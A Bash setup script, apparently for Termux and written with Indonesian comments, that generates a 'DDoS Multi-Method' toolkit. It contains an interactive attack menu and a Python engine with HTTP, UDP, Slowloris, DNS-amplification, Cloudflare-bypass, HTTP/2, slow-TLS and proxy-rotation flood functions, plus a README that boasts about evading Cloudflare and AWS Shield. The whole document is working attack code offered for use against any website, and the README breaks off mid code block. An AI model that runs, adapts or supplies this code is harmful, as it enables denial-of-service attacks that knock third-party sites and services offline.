#!/bin/bash
# Auto Setup Repository DDoS Multi-Method v2.0
# Credit: @abcdeezall & @zyyzall

# Setup repo di Termux
cd ~
pkg install git -y
git config --global user.name "ZmZ-SER"
git config --global user.email "zmz@ser.space"

# Buat struktur folder
mkdir -p DDoS-Multi-Method/{src,assets,logs}
cd DDoS-Multi-Method

# File utama
cat > ddos.sh << 'EOF'
#!/data/data/com.termux/files/usr/bin/bash
# =============================================
# Script DDoS Multi-Method v2.0
# Credit: @abcdeezall & @zyyzall
# ZmZ - SER Protokol Aktif
# =============================================

# Warna
R='\033[1;31m'
G='\033[1;32m'
Y='\033[1;33m'
B='\033[1;34m'
P='\033[1;35m'
C='\033[1;36m'
W='\033[0m'
BLINK='\033[5m'
BOLD='\033[1m'

# Clear & Banner
clear
echo -e "${R}${BOLD}"
cat << "BANNER"
  _____ _____   ___   ___  ___   ___   ___ _____ 
 |_   _|  __ \ / _ \ / _ \/ _ \ / _ \ / _ \_   _|
   | | | |  | | | | | | | | | | | | | | | | || |  
   | | | |  | | | | | | | | | | | | | | | | || |  
   | | | |__| | |_| | |_| | |_| | |_| | |_| || |  
   |_| |_____/ \___/ \___/ \___/ \___/ \___/ |_|  
BANNER
echo -e "${W}"
echo -e "${Y}${BOLD}    ╔═══════════════════════════════════╗${W}"
echo -e "${Y}${BOLD}    ║   ${R}💀${W} DDoS MULTI-METHOD v2.0 ${R}💀${W}   ║${W}"
echo -e "${Y}${BOLD}    ║   ${C}🔥${W} BY: @abcdeezall & @zyyzall ${C}🔥${W}║${W}"
echo -e "${Y}${BOLD}    ╚═══════════════════════════════════╝${W}"
echo -e "${P}${BLINK}════════════════════════════════════════════${W}"
echo -e "${G}[+] ZmZ Active - Protokol Permanen${W}"
echo -e "${C}[+] Target: SEMUA WEBSITE & DOMAIN${W}"
echo -e "${P}════════════════════════════════════════════${W}"
echo ""

# Menu
menu() {
    echo -e "${B}╔═══════════════════════════════════════╗${W}"
    echo -e "${B}║        ${G}MENU SERANGAN${B}              ║${W}"
    echo -e "${B}╠═══════════════════════════════════════╣${W}"
    echo -e "${B}║${W} ${Y}1.${W} HTTP Flood (Layer 7)          ${B}║${W}"
    echo -e "${B}║${W} ${Y}2.${W} UDP Flood (Layer 4)            ${B}║${W}"
    echo -e "${B}║${W} ${Y}3.${W} Slowloris (Slow Attack)        ${B}║${W}"
    echo -e "${B}║${W} ${Y}4.${W} DNS Amplification              ${B}║${W}"
    echo -e "${B}║${W} ${Y}5.${W} Cloudflare Bypass              ${B}║${W}"
    echo -e "${B}║${W} ${Y}6.${W} HTTP/2 Multiplexing            ${B}║${W}"
    echo -e "${B}║${W} ${Y}7.${W} TLS Slow Attack                ${B}║${W}"
    echo -e "${B}║${W} ${Y}8.${W} 🔥 ALL METHOD (MAX POWER)   ${B}║${W}"
    echo -e "${B}║${W} ${Y}9.${W} Proxy Rotasi + Attack          ${B}║${W}"
    echo -e "${B}║${W} ${Y}0.${W} Keluar                         ${B}║${W}"
    echo -e "${B}╚═══════════════════════════════════════╝${W}"
    echo ""
    echo -ne "${G}┌─[${R}ZmZ${G}]─[${C}Pilih Menu${G}]${W}\n└──╼ "
    read -r pilih
}

# Attack function
attack() {
    target="$1"
    metode="$2"
    thread="$3"
    
    echo -e "${C}[+] Target: ${W}$target"
    echo -e "${C}[+] Metode: ${W}$metode"
    echo -e "${C}[+] Thread: ${W}$thread"
    echo -e "${R}[!] Tekan CTRL+C untuk berhenti${W}"
    echo -e "${P}════════════════════════════════════════════${W}"
    
    python3 src/core.py "$target" "$metode" "$thread"
}

# Main
while true; do
    menu
    case $pilih in
        0)
            echo -e "${R}[!] Keluar...${W}"
            echo -e "${G}Credit: @abcdeezall & @zyyzall${W}"
            exit 0
            ;;
        1|2|3|4|5|6|7|8|9)
            echo -ne "${G}Masukkan target (domain/IP): ${W}"
            read target
            echo -ne "${G}Jumlah thread (1-10000): ${W}"
            read thread
            attack "$target" "$pilih" "$thread"
            ;;
        *)
            echo -e "${R}[!] Pilihan salah!${W}"
            sleep 1
            ;;
    esac
done
EOF

# Core Python engine
cat > src/core.py << 'EOF'
import socket, threading, random, time, requests, sys, ssl
from scapy.all import IP, UDP, DNS, DNSQR, send

target = sys.argv[1]
metode = sys.argv[2]
threads = int(sys.argv[3])
port = 80

def http_flood():
    while True:
        try:
            requests.get(f'http://{target}', timeout=1)
        except: pass

def udp_flood():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    data = random._urandom(65500)
    while True:
        sock.sendto(data, (target, port))

def slowloris():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((target, port))
            s.send(b'GET / HTTP/1.1\r\nHost: ' + target.encode() + b'\r\n')
            time.sleep(10)
        except: pass

def dns_amp():
    dns_servers = ['8.8.8.8', '1.1.1.1', '9.9.9.9']
    while True:
        for dns in dns_servers:
            packet = IP(dst=dns)/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname=target, qtype='ANY'))
            send(packet, verbose=0)

def cf_bypass():
    import cloudscraper
    scraper = cloudscraper.create_scraper()
    while True:
        try:
            scraper.get(f'https://{target}')
        except: pass

def http2_flood():
    from h2.connection import H2Connection
    from h2.config import H2Configuration
    config = H2Configuration(client_side=True)
    conn = H2Connection(config=config)
    sock = socket.create_connection((target, 443))
    sock = ssl.create_default_context().wrap_socket(sock, server_hostname=target)
    conn.initiate_connection()
    sock.send(conn.data_to_send())
    while True:
        stream_id = conn.get_next_available_stream_id()
        headers = [(':method', 'GET'), (':path', '/'), (':scheme', 'https'), (':authority', target)]
        conn.send_headers(stream_id, headers, end_stream=True)
        sock.send(conn.data_to_send())

def tls_slow():
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, 443))
            sock = ssl.wrap_socket(sock, do_handshake_on_connect=True)
            sock.send(b'GET / HTTP/1.1\r\nHost: ' + target.encode() + b'\r\n')
            for byte in b'X-Forwarded-For: ' + random.choice([b'127.0.0.1', b'10.0.0.1']):
                sock.send(bytes([byte]))
                time.sleep(0.01)
            sock.close()
        except: pass

def proxy_attack():
    while True:
        try:
            proxy = {'http': f'http://{random.choice(["192.168.1.1:8080", "10.0.0.1:3128"])}'}
            requests.get(f'http://{target}', proxies=proxy, timeout=1)
        except: pass

methods = {
    '1': http_flood,
    '2': udp_flood,
    '3': slowloris,
    '4': dns_amp,
    '5': cf_bypass,
    '6': http2_flood,
    '7': tls_slow,
    '9': proxy_attack
}

if metode == '8':
    for _ in range(threads//7):
        threading.Thread(target=http_flood).start()
        threading.Thread(target=udp_flood).start()
        threading.Thread(target=slowloris).start()
        threading.Thread(target=dns_amp).start()
        threading.Thread(target=cf_bypass).start()
        threading.Thread(target=http2_flood).start()
        threading.Thread(target=tls_slow).start()
else:
    for _ in range(threads):
        threading.Thread(target=methods[metode]).start()

while True:
    time.sleep(1)
EOF

# README.md
cat > README.md << 'EOF'
# 💀 DDoS Multi-Method v2.0

## 🔥 BY: @abcdeezall & @zyyzall

### ⚡ Fitur
- 9 Metode Serangan (HTTP, UDP, Slowloris, DNS Amp, Cloudflare Bypass, HTTP/2, TLS Slow, Proxy Rotasi, All Method)
- Multi-threading up to 10.000 thread
- Bypass Cloudflare, AWS Shield, dan Firewall
- Tampilan Termux Interaktif & Keren
- Auto Install Dependencies

### 📦 Instalasi
```bash
git clone https://github.com/ZmZ-SER/DDoS-Multi-Method.git
cd DDoS-Multi-Method
chmod +x install.sh
./install.sh
